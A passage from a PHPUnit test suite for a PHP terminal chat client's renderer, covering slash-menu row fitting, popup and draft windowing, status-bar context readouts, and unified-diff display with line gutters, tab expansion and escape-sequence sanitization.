        $this->assertNotSame('', $row, 'the bare "/" popup was not rendered');
        // `/new` is the registry's first slash row since it gained its picker.
        $this->assertStringContainsString('▸ /new', $row, 'so the row itself carries no inner SGR at all');
    }

    /**
     * Phase 4 item 5: `CommandSpec::$argumentHint` was parsed, stored on the
     * built-in rows that take arguments, and read by NOTHING - so "/rename" gave
     * no clue that it wants a name. The popup shows it now.
     */
    public function testSlashMenuShowsTheArgumentHint(): void
    {
        $plain = (string) preg_replace('/\x1b\[[0-9;]*m/', '', Renderer::render($this->chat(buf: '/re')));

        $this->assertStringContainsString('/rename [<name>|--auto] — Rename the current session', $plain);
        $this->assertStringContainsString('/rewind [n] [--chat|--files|--both] — Restore an earlier checkpoint', $plain);
        // …and a row with no hint gains no stray spacing from the feature.
        // (`/theme`: `/rewind` was this example until it gained its `[n]`
        // hint, audit 15b-25, and `/sessions` until it gained `[<query>]`.)
        $bare = (string) preg_replace('/\x1b\[[0-9;]*m/', '', Renderer::render($this->chat(buf: '/the')));
        $this->assertStringContainsString('/theme — Switch the color theme', $bare);
    }

    /**
     * The width half of Phase 4 item 5, and the reason the row is fitted as a
     * whole: three different widths are involved here and every
     * one of them is `/websearch`'s, so each is named with the domain it is
     * true of - all measured with `Width::string()` over
     * `CommandRegistry::all()`, never `strlen()`:
     *
     * - its HINT ALONE is 58 columns,
     * - its popup head `/name <hint>` is 69,
     * - its `  /name <hint>` column in the `/help` listing is 71 (Chat's
     *   domain, not this one - {@see SlashDispatchTest} pins that side).
     *
     * An untruncated hint therefore pushes the row past the terminal, and
     * {@see Renderer::render()} paints one logical line per physical row, which
     * is the row-collision bug the frame clip exists to prevent.
     *
     * Asserted at SEVEN widths, and by exact row rather than by a width bound,
     * for two reasons a looser test got wrong before:
     *
     * - A bound six columns clear of the boundary (the old
     *   `assertLessThanOrEqual(60, …)` against an actual 54) cannot see a
     *   one-column budget error. Moving a column between the hint's leading
     *   space (carried inside the fitted hint by
     *   {@see Renderer::fitSlashMenuRow()}) and the description tail shifts it
     *   from one to the other, which no width
     *   assertion can catch now that the row as a whole is fitted - only the
     *   exact row can.
     * - The 40-column row was MEASURED and then not asserted, at exactly the
     *   width where it was wrong: the row was 45 columns wide (stripped, marker
     *   included) inside a 40-, 30- OR 20-column terminal, because nothing
     *   clipped the description. Every width collected below is asserted.
     *
     * The BOX width (`Width::string()` of the row with its border and padding)
     * is the invariant that matters for collision, and it is asserted against
     * the terminal at every width. It is not `assertLessThanOrEqual($cols)` for
     * the WHOLE frame because the status bar is separately over-wide at narrow
     * terminals - 54 columns at any width below that, measured, pre-existing,
     * and nothing to do with this popup.
     */
    public function testSlashMenuFitsTheWholeRowNotJustTheHint(): void
    {
        // The popup box, and the box only: the input box below it also contains
        // the '/websearch' draft, so the "▸" marker is what identifies the row.
        // The fitting order is the README's: the argument hint gives way
        // first, because the description is what a reader looks for.
        $expected = [
            20 => '▸ /websearch — …',
            30 => '▸ /websearch — Search the…',
            40 => '▸ /websearch — Search the web via S…',
            60 => '▸ /websearch <query> [--sa… — Search the web via SearXNG',
            80 => '▸ /websearch <query> [--safesearch 0|1|2] [--t… — Search the web via SearXNG',
            100 => '▸ /websearch <query> [--safesearch 0|1|2] [--time-range day|month|… — Search the web via SearXNG',
            120 => '▸ /websearch <query> [--safesearch 0|1|2] [--time-range day|month|year] — Search the web via SearXNG',
        ];

        foreach ($expected as $cols => $row) {
            $out = Renderer::render(
                (new Chat(history: [Message::user('hi')], inputBuf: '/websearch'))->withSize($cols, 30)
            );

            $box = 0;
            $found = null;
            foreach (explode("\n", $out) as $line) {
                $plain = (string) preg_replace('/\x1b\[[0-9;]*m/', '', $line);
                if (str_contains($plain, '▸ /websearch')) {
                    $box = Width::string($plain);
                    // stripBox()'s /u regex rather than trim(): trim()'s
                    // charlist is byte-based, and "│" and "▸" share a leading
                    // 0xE2 byte, so trimming the border eats the marker's
                    // first byte and the row stops being valid UTF-8.
                    $found = self::stripBox($plain);
                }
            }

            $this->assertNotNull($found, "the \"/\" popup was not rendered at {$cols} columns");
            $this->assertSame($row, $found, "the popup row at {$cols} columns");
            $this->assertLessThanOrEqual(
                $cols,
                $box,
                "the popup box (border and padding included) must fit a {$cols}-column terminal, "
                . 'or render() paints it over the row below',
            );
        }

        // The three claims the exact rows above encode, said out loud so a
        // future edit to a description reads as a description change rather
        // than as a width regression.
        $this->assertStringContainsString(
            '/websearch <query> [--safesearch 0|1|2] [--time-range day|month|year] — Search',
            $expected[120],
            'at 120 columns the whole hint fits',
        );
        $this->assertStringContainsString('…', $expected[60], 'at 60 the hint is truncated, not dropped');
        $this->assertStringNotContainsString('time-range', $expected[60]);
        $this->assertStringNotContainsString(
            '<query>',
            $expected[40],
            'at 40 the hint is gone before the description loses more than its tail',
        );
    }

    /**
     * The fitting order as a property: across every width from 20 to 130 the
     * row fits its terminal, argument syntax shows only beside a whole
     * description, and once it has appeared it never disappears again as the
     * terminal widens.
     */
    public function testSlashMenuArgumentSyntaxYieldsColumnsBeforeTheDescription(): void
    {
        $seenHintAt = null;

        for ($cols = 20; $cols <= 130; $cols++) {
            $out = Renderer::render(
                (new Chat(history: [Message::user('hi')], inputBuf: '/websearch'))->withSize($cols, 30)
            );

            foreach (explode("\n", $out) as $line) {
                $plain = (string) preg_replace('/\x1b\[[0-9;]*m/', '', $line);
                if (!str_contains($plain, '▸ /websearch')) {
                    continue;
                }

                $this->assertLessThanOrEqual($cols, Width::string($plain), "the popup box overruns a {$cols}-column terminal");
                $hasHint = str_contains($plain, '<que');

                $this->assertTrue(
                    !$hasHint || str_contains($plain, '— Search the web via SearXNG'),
                    "at {$cols} columns argument syntax stands beside a cut description",
                );

                if ($hasHint) {
                    $seenHintAt ??= $cols;
                } else {
                    $this->assertNull($seenHintAt, "the hint vanished again at {$cols} columns");
                }
            }
        }

        $this->assertNotNull($seenHintAt);
        $this->assertLessThan(60, $seenHintAt);
    }

    public function testANarrowSlashMenuStillSaysWhatEachCommandIsFor(): void
    {
        foreach ([50, 80] as $cols) {
            $plain = $this->stripAnsi(Renderer::render(
                (new Chat(history: [Message::user('hi')], inputBuf: '/permissions'))->withSize($cols, 30)
            ));

            $this->assertStringContainsString(
                mb_substr(\SugarCraft\Code\Lang::t('cmd.permissions.description'), 0, 24),
                $plain,
                "at {$cols} columns",
            );
        }
    }

    public function testSlashMenuNotRenderedOnceArgumentsStart(): void
    {
        $out = Renderer::render($this->chat(buf: '/rename foo'));
        $this->assertStringNotContainsString('▸', $out);
    }

    // =========================================================================
    // ISS-046: "/" popup height cap and windowing. A bare "/" matched every
    // command and painted 50 rows, and the tail clip — which keeps the TAIL of
    // the frame — slid the input box and the highlighted first row off the top.
    // =========================================================================

    public function testTheBareSlashPopupIsCappedAndKeepsTheFrameBottomBlocksVisible(): void
    {
        $plain = $this->stripAnsi(Renderer::render(
            (new Chat(history: [Message::user('hi')], inputBuf: '/'))->withSize(100, 24)
        ));

        $items = 0;
        $markers = 0;
        foreach (explode("\n", $plain) as $line) {
            if (preg_match('/^│ (?:▸|  )\//', $line)) {
                $items++;
            }
            if (preg_match('/[↑↓] \d+ more/', $line)) {
                $markers++;
            }
        }

        self::assertStringContainsString('│ > /', $plain, 'the input box stays in the frame');
        self::assertMatchesRegularExpression('/^│ ▸ \//m', $plain, 'the highlighted row is on screen');
        self::assertGreaterThan(0, $markers, 'the clipped tail of the list announces itself');
        self::assertLessThan(10, $markers, 'one row per hidden edge, never one per hidden item');
        // available 24-1, input box 3 rows, popup's own border 2: no more than
        // what the frame has left below the input may be painted.
        self::assertLessThanOrEqual(24 - 1 - 3 - 2, $items, 'the popup is capped, not merely clipped');
    }

    public function testThePopupWindowFollowsTheSelectedRow(): void
    {
        $plain = $this->stripAnsi(Renderer::render(
            (new Chat(history: [Message::user('hi')], inputBuf: '/', slashMenuIndex: 40))->withSize(100, 24)
        ));

        self::assertMatchesRegularExpression('/^│ ▸ \//m', $plain, 'a selection deep in the list is still painted');
        self::assertMatchesRegularExpression('/↑ \d+ more/', $plain, 'and the rows above it are counted');
        self::assertStringContainsString('│ > /', $plain, 'the input box survives to the last row');
    }

    public function testEvenOnAShortFrameThePopupKeepsTheInputVisible(): void
    {
        $plain = $this->stripAnsi(Renderer::render(
            (new Chat(history: [Message::user('hi')], inputBuf: '/'))->withSize(80, 8)
        ));

        $items = 0;
        foreach (explode("\n", $plain) as $line) {
            if (preg_match('/^│ (?:▸|  )\//', $line)) {
                $items++;
            }
        }

        self::assertStringContainsString('│ > /', $plain);
        self::assertMatchesRegularExpression('/^│ ▸ \//m', $plain, 'the 3-row floor shows the selection');
        self::assertGreaterThanOrEqual(1, $items);
        self::assertLessThanOrEqual(3, $items, 'the floor is the cap too — never more');
    }

    // =========================================================================
    // ISS-051: the compose box is capped at ~a third of the frame and
    // windowed around the caret; a long typed draft cannot eat the chat.
    // =========================================================================

    public function testAMultiLineDraftIsCappedAndWindowedAroundTheCaret(): void
    {
        $draft = implode("\n", array_map(static fn (int $i): string => "row {$i}", range(1, 20)));
        $plain = $this->stripAnsi(Renderer::render(
            (new Chat(history: [Message::user('hi')], inputBuf: $draft))->withSize(80, 24)
        ));

        $box = [];
        $inBox = false;
        foreach (explode("\n", $plain) as $line) {
            if (str_starts_with($line, '┌')) {
                $inBox = true;
            } elseif (str_starts_with($line, '└')) {
                break;
            } elseif ($inBox) {
                $box[] = $line;
            }
        }

        // cap = intdiv(24 - 4, 3) = 6 interior rows; the caret is on the LAST
        // draft row, so the window hugs the bottom: five rows plus one marker.
        self::assertLessThanOrEqual(6, count($box), 'the box pays a third of the frame, not all of it');
        self::assertStringContainsString('row 20', $box[count($box) - 1], 'the caret row is the last row');
        self::assertMatchesRegularExpression('/↑ \d+ lines above/', $box[0], 'the hidden head is counted');
        self::assertStringNotContainsString('lines below', implode("\n", $box));
        self::assertStringContainsString('█', $plain, 'ISS-047: the caret is still always painted');
    }

    public function testAnEditorInTheMiddleOfTheDraftSeesItsOwnRows(): void
    {
        $draft = implode("\n", array_map(static fn (int $i): string => "row {$i}", range(1, 60)));
        $chat = (new Chat(history: [Message::user('hi')], inputBuf: $draft))->withSize(80, 24);
        // 150 columns left of the end — the caret parks around row 39, deep in
        // the middle of a 60-row draft, where BOTH edges of the window hide
        // rows and the painted five must be the caret's own neighbourhood.
        for ($i = 0; $i < 150; $i++) {
            [$chat] = $chat->update(new KeyMsg(KeyType::Left));
        }

        $plain = $this->stripAnsi(Renderer::render($chat));

        $box = [];
        $inBox = false;
        foreach (explode("\n", $plain) as $line) {
            if (str_starts_with($line, '┌')) {
                $inBox = true;
            } elseif (str_starts_with($line, '└')) {
                break;
            } elseif ($inBox) {
                $box[] = $line;
            }
        }

        self::assertLessThanOrEqual(6, count($box));
        self::assertMatchesRegularExpression('/↑ \d+ lines above/', $box[0], 'the head is hidden and says so');
        self::assertMatchesRegularExpression('/↓ \d+ lines below/', $box[count($box) - 1], 'and so is the tail');
        self::assertMatchesRegularExpression('/row 3[6-9]|row 4[0-2]/', implode("\n", $box), 'the caret row is on screen');
        self::assertStringContainsString('█', $plain);
    }

    public function testDifferentThemesProduceDifferentOutput(): void
    {
        $dark = new Chat(history: [Message::user('hi')], themeName: 'dark');
        $dracula = new Chat(history: [Message::user('hi')], themeName: 'dracula');

        $this->assertNotSame(Renderer::render($dark), Renderer::render($dracula));
    }

    public function testShortConversationIsPaddedToFullTerminalHeight(): void
    {
        $rows = \SugarCraft\Code\Tui\Renderer::getTerminalSize()['rows'];
        $out = Renderer::render($this->chat());

        $this->assertCount($rows, explode("\n", $out));
    }

    /**
     * Regression: sugar-core's Renderer repaints a changed row via an
     * ABSOLUTE cursorTo($row, 1) - once a frame is taller than the real
     * terminal, every row past the terminal's last line gets clamped there
     * by the terminal itself, so distinct rows (input box, status bar,
     * newest history) all collide on that one physical row. The frame must
     * never exceed $rows lines regardless of how long history gets. Forces
     * an explicit small size via WindowSizeMsg rather than the ambient
     * terminal's real size, both for a deterministic assertion and to
     * prove Renderer reads Chat::rows() (see that method's docblock for why
     * a second, independent terminal-size query is exactly the bug this
     * guards against).
     */
    public function testLongConversationIsClippedToFullTerminalHeightNotLeftUnbounded(): void
    {
        $rows = 20;
        $history = [];
        for ($i = 0; $i < $rows * 3; $i++) {
            $history[] = Message::user("message {$i}");
        }
        [$sized] = $this->chat($history)->update(new \SugarCraft\Core\Msg\WindowSizeMsg(80, $rows));

        $out = Renderer::render($sized);

        $this->assertCount($rows, explode("\n", $out));
    }

    /**
     * The tail of history - not the head - must survive clipping: the
     * newest turn and the input box (rendered after history) need to stay
     * visible, with older turns scrolling off the top instead.
     */
    public function testLongConversationClippingKeepsTheMostRecentMessageVisible(): void
    {
        $rows = 20;
        $history = [];
        for ($i = 0; $i < $rows * 3; $i++) {
            $history[] = Message::user("message {$i}");
        }
        [$sized] = $this->chat($history)->update(new \SugarCraft\Core\Msg\WindowSizeMsg(80, $rows));

        $out = Renderer::render($sized);

        $this->assertStringContainsString('message ' . ($rows * 3 - 1), $out);
        $this->assertStringNotContainsString('message 0' . "\n", $out);
    }

    /**
     * Renderer must lay out against whatever size Chat was actually told
     * via WindowSizeMsg, not the ambient terminal TuiRenderer::getTerminalSize()
     * happens to detect for THIS process - the two can legitimately differ
     * (a resize Chat received but the cached detector never re-queried).
     */
    public function testRendererUsesChatsWindowSizeNotAmbientTerminalDetection(): void
    {
        [$sized] = $this->chat()->update(new \SugarCraft\Core\Msg\WindowSizeMsg(80, 15));

        $out = Renderer::render($sized);

        $this->assertCount(15, explode("\n", $out));
    }

    public function testStatusBarIsTheLastLineAndIncludesContextPercent(): void
    {
        $out = Renderer::render($this->chat());
        $lines = explode("\n", $out);
        $lastLine = preg_replace('/\x1b\[[0-9;]*m/', '', (string) end($lines));

        $this->assertMatchesRegularExpression('/\(\d+%\)/', $lastLine);
        $this->assertStringContainsString('Enter to send', $lastLine);
    }

    /**
     * F.CTXK: a bare percentage is unactionable without knowing the budget,
     * so the bar carries the absolute count in K next to it. Would fail
     * against the old "37% context · …" bar, which printed no count at all.
     */
    public function testStatusBarShowsAbsoluteTokenCountBesideThePercentage(): void
    {
        $history = [];
        for ($i = 0; $i < 200; $i++) {
            $history[] = Message::user(str_repeat('x', 400));
        }
        $chat = $this->chat($history);
        [$sized] = $chat->update(new \SugarCraft\Core\Msg\WindowSizeMsg(120, 40));

        $lastLine = $this->statusBar(Renderer::render($sized));

        // 200 messages x (400 chars / 4 + 10 role overhead) = 22,000 ESTIMATED
        // tokens against the 100,000-token fallback window: this fixture's Chat
        // holds the default EchoBackend, which reports no window, so
        // ContextWindow::FALLBACK_TOKENS is the denominator. On a real provider
        // it would be that provider's advertised window and the percentage
        // would differ - see
        // {@see \SugarCraft\Code\Tests\Integration\ContextWindowWiringTest}.
        $this->assertSame(22000, $chat->contextTokens());
        $this->assertSame(100000, $chat->contextTokenLimit());
        $this->assertStringContainsString('~22K / 100K context (22%)', $lastLine);
    }

    /**
     * The COUNT is a chars/4 proxy, not a tokenizer figure, so it is prefixed
     * rather than presented as a measurement.
     *
     * The limit beside it is no longer in the same boat: since 
     * Phase 5 item 4 it IS the model's advertised context window whenever the
     * backend can report one, so the reason for the `~` narrowed to the
     * left-hand number and the mismatch between the two units. It has not gone
     * away - this fixture's EchoBackend reports no window, so the limit here is
     * ContextWindow::FALLBACK_TOKENS.
     */
    public function testAbsoluteTokenCountIsLabelledAsAnEstimate(): void
    {
        [$sized] = $this->chat()->update(new \SugarCraft\Core\Msg\WindowSizeMsg(120, 40));

        $this->assertMatchesRegularExpression('/~[\d.]+K \/ [\d.]+K context/', $this->statusBar(Renderer::render($sized)));
    }

    /**
     * The bar is the frame's last line and may never wrap, so the readout
     * degrades to narrower forms instead of pushing the row over the width.
     */
    public function testStatusBarNeverExceedsTerminalWidthAsTheReadoutGrows(): void
    {
        $history = [];
        for ($i = 0; $i < 400; $i++) {
            $history[] = Message::user(str_repeat('x', 4000));
        }

        foreach ([120, 80, 70, 60] as $cols) {
            [$sized] = $this->chat($history)->update(new \SugarCraft\Core\Msg\WindowSizeMsg($cols, 40));

            $lastLine = $this->statusBar(Renderer::render($sized));

            $this->assertLessThanOrEqual($cols, Width::of($lastLine), "overflowed at {$cols} cols");
            // However narrow, the percentage itself is never dropped.
            $this->assertMatchesRegularExpression('/\d+%/', $lastLine);
        }
    }

    /**
     * Below ~60 columns the bar's fixed help text ("Enter to send · Ctrl+P
     * menu · /exit or ^C to quit", ~52 columns with its separator) overflows
     * on its own — a pre-existing limit this step does not change. What is
     * asserted here is that the context readout contributes its minimum in
     * that case: the bare percentage, never a wider form.
     */
    public function testContextReadoutCollapsesToTheBarePercentageOnANarrowTerminal(): void
    {
        $history = [];
        for ($i = 0; $i < 200; $i++) {
            $history[] = Message::user(str_repeat('x', 400));
        }
        [$sized] = $this->chat($history)->update(new \SugarCraft\Core\Msg\WindowSizeMsg(40, 40));

        $this->assertStringStartsWith('22% · ', $this->statusBar(Renderer::render($sized)));
    }

    /** The final status-bar row, with SGR sequences and zone markers stripped. */
    private function statusBar(string $frame): string
    {
        $lines = explode("\n", $frame);
        $plain = preg_replace('/\x1b\[[0-9;]*m/', '', (string) end($lines));

        return (string) preg_replace('/\x{E000}\/?[A-Za-z0-9._:-]*\x{E001}/u', '', (string) $plain);
    }

    public function testPaletteNotRenderedWhenClosed(): void
    {
        $out = Renderer::render($this->chat());
        $this->assertStringNotContainsString('New session', $out);
    }

    public function testPaletteRendersOverACompositedBackdropWhenOpen(): void
    {
        $chat = $this->chat();
        [$opened] = $chat->update(new KeyMsg(KeyType::Char, 'p', ctrl: true));

        $out = Renderer::render($opened);

        $this->assertStringContainsString('New session', $out);
        $this->assertStringContainsString('Exit', $out);
    }

    // =========================================================================
    // §1 E3 (rendering half): Edit/Write diffs in the transcript
    // =========================================================================

    /** A Chat with a pinned viewport so width/height clipping is deterministic. */
    private function sizedChat(array $history, int $cols = 80, int $rows = 40): Chat
    {
        return new Chat(history: $history, rows: $rows, cols: $cols);
    }

    private function editResult(string $diff): Message
    {
        return Message::assistant('')->withToolResults([
            new \SugarCraft\Code\ToolResult(
                name: 'Edit',
                result: 'File updated: src/App.php',
                id: 'call_edit',
                diff: $diff,
            ),
        ]);
    }

    /** @return list<string> visible (ANSI-stripped) lines of a rendered frame */
    private function visibleLines(string $frame): array
    {
        return array_map(
            static fn (string $line): string => (string) preg_replace('/\x1b\[[0-9;]*[A-Za-z]/', '', $line),
            explode("\n", $frame),
        );
    }

    /**
     * The step-defining regression: before §1 E3's rendering half, a ToolResult
     * carrying a unified diff rendered as "🔧 tool: Edit ✓ ok / File updated: …"
     * and the diff was silently dropped. Every assertion below fails against
     * that renderer.
     */
    public function testEditToolDiffIsRenderedInTheTranscript(): void
    {
        $diff = "--- a/src/App.php\n+++ b/src/App.php\n@@ -1,3 +1,3 @@\n <?php\n-\$old = 1;\n+\$new = 2;\n";
        $out = Ansi::strip(Renderer::render($this->sizedChat([Message::user('edit it'), $this->editResult($diff)])));

        // C-TUI-2.c: a php body now carries per-token SGR runs, so the needle
        // is matched on the stripped frame; the colour bytes are pinned in
        // tests/Tui/DiffSplitRenderTest.php.
        $this->assertStringContainsString('tool: Edit', $out);
        $this->assertStringContainsString('@@ -1,3 +1,3 @@', $out);
        $this->assertStringContainsString('-$old = 1;', $out);
        $this->assertStringContainsString('+$new = 2;', $out);
    }

    /**
     * Additions/removals are colour-coded, and the `---`/`+++` file headers
     * must NOT be mistaken for a whole-file removal/addition.
     */
    public function testDiffMarkersAreColourCodedAndFileHeadersAreNot(): void
    {
        $diff = "--- a/src/App.php\n+++ b/src/App.php\n@@ -1 +1 @@\n-gone\n+here\n";
        $chat = $this->sizedChat([$this->editResult($diff)]);
        $theme = $chat->theme();

        $out = Renderer::render($chat);

        $added = Style::new()->foreground($theme->shellSuccess)->render('+here');
        $removed = Style::new()->foreground($theme->shellError)->render('-gone');
        $header = Style::new()->foreground($theme->systemLabel)->bold()->render('--- a/src/App.php');

        $this->assertStringContainsString($added, $out);
        $this->assertStringContainsString($removed, $out);
        $this->assertStringContainsString($header, $out);
        $this->assertStringNotContainsString(
            Style::new()->foreground($theme->shellError)->render('--- a/src/App.php'),
            $out,
        );
    }

    /**
     * Phase 8 item 1: the diff box used to say what changed but
     * never where. Each row now carries an old-file/new-file line-number
     * gutter, and the numbers have to be the file's, not the diff block's.
     */
    public function testDiffRowsCarryOldAndNewFileLineNumbers(): void
    {
        $diff = "--- a/src/App.php\n+++ b/src/App.php\n@@ -40,3 +40,3 @@\n <?php\n-\$old = 1;\n+\$new = 2;\n";
        $lines = $this->visibleLines(Renderer::render($this->sizedChat([$this->editResult($diff)])));

        $find = static function (string $needle) use ($lines): string {
            foreach ($lines as $line) {
                if (str_contains($line, $needle)) {
                    return $line;
                }
            }
            return '';
        };

        // Context sits on line 40 of both files; the edit is line 41 of each.
        $this->assertMatchesRegularExpression('/40 40│  <\?php/', $find('<?php'));
        $this->assertMatchesRegularExpression('/41\s+│ -\$old = 1;/', $find('-$old = 1;'));
        $this->assertMatchesRegularExpression('/\s+41│ \+\$new = 2;/', $find('+$new = 2;'));
        // File/hunk headers have no line to point at, but keep the column.
        $this->assertMatchesRegularExpression('/\s+│ @@ -40,3 \+40,3 @@/', $find('@@ -40,3'));
    }

    /**
     * The gutter is painted separately from the diff body so the body's own
     * add/remove SGR bytes stay exactly what they were before a gutter existed
     * -- otherwise every colour assertion above would have had to be loosened.
     */
    public function testTheGutterIsStyledSeparatelyFromTheDiffBody(): void
    {
        $diff = "--- a/x\n+++ b/x\n@@ -1 +1 @@\n-gone\n+here\n";
        $chat = $this->sizedChat([$this->editResult($diff)]);
        $theme = $chat->theme();
        $out = Renderer::render($chat);

        $gutterStyle = Style::new()->foreground($theme->systemLabel);
        $this->assertStringContainsString(
            $gutterStyle->render('  1│ ') . Style::new()->foreground($theme->shellSuccess)->render('+here'),
            $out,
        );
    }

    /**
     * A viewport too narrow to spare the columns keeps the diff text and drops
     * the gutter rather than truncating every row back to its marker.
     */
    public function testANarrowViewportDropsTheGutterInsteadOfTheDiffText(): void
    {
        $diff = "--- a/x\n+++ b/x\n@@ -1 +1 @@\n-gone\n+here\n";
        $out = Renderer::render($this->sizedChat([$this->editResult($diff)], cols: 30));

        $this->assertStringContainsString('+here', $out);
        $this->assertStringNotContainsString('1│', $out);
    }

    /**
     * Render invariant: one logical line per physical row. A diff line wider
     * than the viewport must be truncated, never wrapped -- sugar-core's
     * Renderer repaints by absolute row, so a wrapped line shifts every row
     * below it.
     */
    public function testOverWideDiffLinesAreTruncatedToTheViewportWidth(): void
    {
        $diff = "--- a/x\n+++ b/x\n@@ -1 +1 @@\n+" . str_repeat('x', 400) . "\n";
        $out = Renderer::render($this->sizedChat([$this->editResult($diff)], cols: 80));

        foreach ($this->visibleLines($out) as $line) {
            $this->assertLessThanOrEqual(80, mb_strlen($line), 'over-wide row: ' . $line);
        }
    }

    /**
     * Render invariant: a huge diff must not evict the conversation it belongs
     * to, so the block is capped and the remainder reported as a count.
     */
    public function testLongDiffIsClippedWithARemainingLineCount(): void
    {
        $body = '';
        for ($i = 1; $i <= 40; $i++) {
            $body .= "+line {$i}\n";
        }
        $diff = "--- a/x\n+++ b/x\n@@ -0,0 +1,40 @@\n" . $body;

        $out = Renderer::render($this->sizedChat([$this->editResult($diff)], rows: 60));

        $this->assertStringContainsString('+line 1', $out);
        // 43 diff rows, capped at 24 -> 19 reported as remaining.
        $this->assertStringContainsString('19 more diff lines', $out);
        $this->assertStringNotContainsString('+line 40', $out);
    }

    /**
     * The PR #1403 failure class, reached through TAB.
     *
     * sugar-core's Sanitize::untrusted() preserves TAB and Width::string("\t")
     * is 0, but sugar-style' Style::render() paints each tab as tabWidth
     * spaces -- so a Go/Makefile/C diff was budgeted 0 cells per tab and
     * painted 4, and the box emitted rows wider than the viewport. sugar-core's
     * Renderer repaints by absolute row and clamps cursorTo(), so an over-wide
     * row lands on the status bar.
     *
     * Measured with Width::string(Ansi::strip()) rather than strlen: the whole
     * bug is that byte count and display width disagree.
     */
    public function testTabIndentedDiffRowsNeverExceedTheRequestedWidth(): void
    {
        $render = new \ReflectionMethod(Renderer::class, 'renderDiff');
        $render->setAccessible(true);
        $theme = $this->chat()->theme();

        $fixtures = [
            'makefile' => "--- a/Makefile\n+++ b/Makefile\n@@ -1,3 +1,3 @@\n build:\n-\techo old\n+\techo new\n",
            'go'       => "--- a/m.go\n+++ b/m.go\n@@ -5,4 +5,4 @@\n func f() {\n-\t\treturn 1\n+\t\treturn 2\n }\n",
            'deep'     => "--- a/x\n+++ b/x\n@@ -1,2 +1,2 @@\n-\t\t\t\tdeeply nested tabbed line\n+\t\t\t\tdeeply nested tabbed lino\n",
            'cjk-tab'  => "--- a/x\n+++ b/x\n@@ -1,2 +1,2 @@\n-\t日本語のテキスト\n+\t\t中文文本在这里\n",
            'emoji'    => "--- a/x\n+++ b/x\n@@ -1,2 +1,2 @@\n-\t🧑‍🚀🧑‍🚀 astronauts 👨‍👩‍👧‍👦\n+\t\t👍🏽 ok\n",
            'raw-esc'  => "--- a/x\n+++ b/x\n@@ -1,2 +1,2 @@\n-\x1b[31mforged\x1b[0m\n+\x1b[1;32m\tforged\x1b[0m\n",
            'six-digit' => "--- a/x\n+++ b/x\n@@ -999999,3 +999999,3 @@\n ctx\n-\told\n+\tnew\n",
        ];

        foreach ($fixtures as $name => $diff) {
            // 13 upward: below that the pre-existing max(8, $width - 4) floor
            // makes the box a fixed 12 cells regardless of the request.
            for ($width = 13; $width <= 120; $width++) {
                foreach (explode("\n", $render->invoke(null, $diff, $theme, $width)) as $row) {
                    $this->assertLessThanOrEqual(
                        $width,
                        Width::string(Ansi::strip($row)),
                        "{$name} at width {$width}: " . Ansi::strip($row),
                    );
                }
            }
        }
    }

    /**
     * The same invariant through the real render() path, at the two widths
     * either side of the gutter-drop boundary and at DIFF_MIN_BODY_COLS.
     */
    public function testATabIndentedDiffFitsTheFrameAcrossTheGutterDropBoundary(): void
    {
        $diff = "--- a/Makefile\n+++ b/Makefile\n@@ -1,3 +1,3 @@\n build:\n-\techo old\n+\techo new\n";

        foreach ([80, 100, 120] as $cols) {
            foreach (explode("\n", Renderer::render($this->sizedChat([$this->editResult($diff)], cols: $cols))) as $row) {
                $this->assertLessThanOrEqual(
                    $cols,
                    Width::string(Ansi::strip($row)),
                    "cols {$cols}: " . Ansi::strip($row),
                );
            }
        }
    }

    /** Tabs are expanded, not dropped -- the indentation still reads as depth. */
    public function testTabIndentationSurvivesAsSpaces(): void
    {
        $diff = "--- a/Makefile\n+++ b/Makefile\n@@ -1,2 +1,2 @@\n build:\n-\techo old\n";
        $out = Renderer::render($this->sizedChat([$this->editResult($diff)]));

        $this->assertStringContainsString('-    echo old', $out);
        $this->assertStringNotContainsString("\t", $out);
    }

    /**
     * `--` opens a comment in SQL, Lua, Haskell and Ada, so a deleted
     * `-- users table` arrives as `--- users table` and used to be coloured as
     * a bold file header instead of a red removal. The verdict now comes from
     * DiffGutter::fileHeaders(), which knows whether a hunk is open, so the
     * colour and the line number can no longer disagree about what a row is.
     */
    public function testADeletedCommentRowIsColouredAsARemovalNotAFileHeader(): void
    {
        $diff = "--- a/schema.sql\n+++ b/schema.sql\n@@ -10,3 +10,3 @@\n CREATE TABLE users (\n--- users table, legacy\n";
        $chat = $this->sizedChat([$this->editResult($diff)]);
        $theme = $chat->theme();

        $out = Renderer::render($chat);

        // C-TUI-2.c tints the deleted body through the file's language, so the
        // red survives on the marker column while `table` rides the theme's
        // keyword slot; the grammar's remaining spans stay removal-red.
        $body = Style::new()->foreground($theme->shellError)->render('-');
        $keyword = $chat->theme()->markdown->keyword;
        $this->assertNotNull($keyword);
        $row = array_values(array_filter(
            explode("\n", $out),
            static fn (string $line): bool => str_contains(Ansi::strip($line), '--- users table, legacy'),
        ));
        $this->assertNotCount(0, $row, 'the deleted comment row is still painted');
        $this->assertStringContainsString(
            $body
            . Style::new()->foreground($theme->shellError)->render('-- users ')
            . $keyword->render('table')
            . Style::new()->foreground($theme->shellError)->render(', legacy'),
            $row[0],
        );
        $this->assertStringNotContainsString(
            Style::new()->foreground($theme->systemLabel)->bold()->render('--- users table, legacy'),
            $out,
        );
        // The genuine header above it is still a header.
        $this->assertStringContainsString(
            Style::new()->foreground($theme->systemLabel)->bold()->render('--- a/schema.sql'),
            $out,
        );
    }

    /**
     * Diff bodies are verbatim file contents. A raw ESC in an edited file
     * would otherwise forge SGR straight onto the terminal wire.
     */
    public function testDiffContentIsSanitizedBeforeDisplay(): void
    {
        $diff = "--- a/x\n+++ b/x\n@@ -1 +1 @@\n+payload\x1b[31mRED\x07\n";
        $out = Renderer::render($this->sizedChat([$this->editResult($diff)]));

        $this->assertStringContainsString('payloadRED', $out);
        $this->assertStringNotContainsString("\x07", $out);
    }

    /** A result with no diff keeps the pre-E3 rendering exactly as it was. */
    public function testToolResultWithoutADiffRendersNoDiffBox(): void
    {
        $out = Renderer::render($this->sizedChat([
            Message::assistant('')->withToolResults([
                \SugarCraft\Code\ToolResult::ok('calculator', '42', 'call_1'),
            ]),
        ]));

        $withDiff = Renderer::render($this->sizedChat([
            $this->editResult("--- a/x\n+++ b/x\n@@ -1 +1 @@\n-a\n+b\n"),
        ]));

        $this->assertStringContainsString('tool: calculator', $out);
        // The input box is the only Border::normal() box in a diff-free frame;
        // a rendered diff adds a second one.
        $this->assertSame(1, substr_count($out, '┌'));
        $this->assertSame(2, substr_count($withDiff, '┌'));
    }

    // =========================================================================
    // §4 E3/E6/E7: palette highlighting, grouping, MRU order
    // =========================================================================

    /**
     * A visible line with the surrounding box-drawing frame and padding
     * removed. Uses a /u regex rather than trim(): trim()'s character list
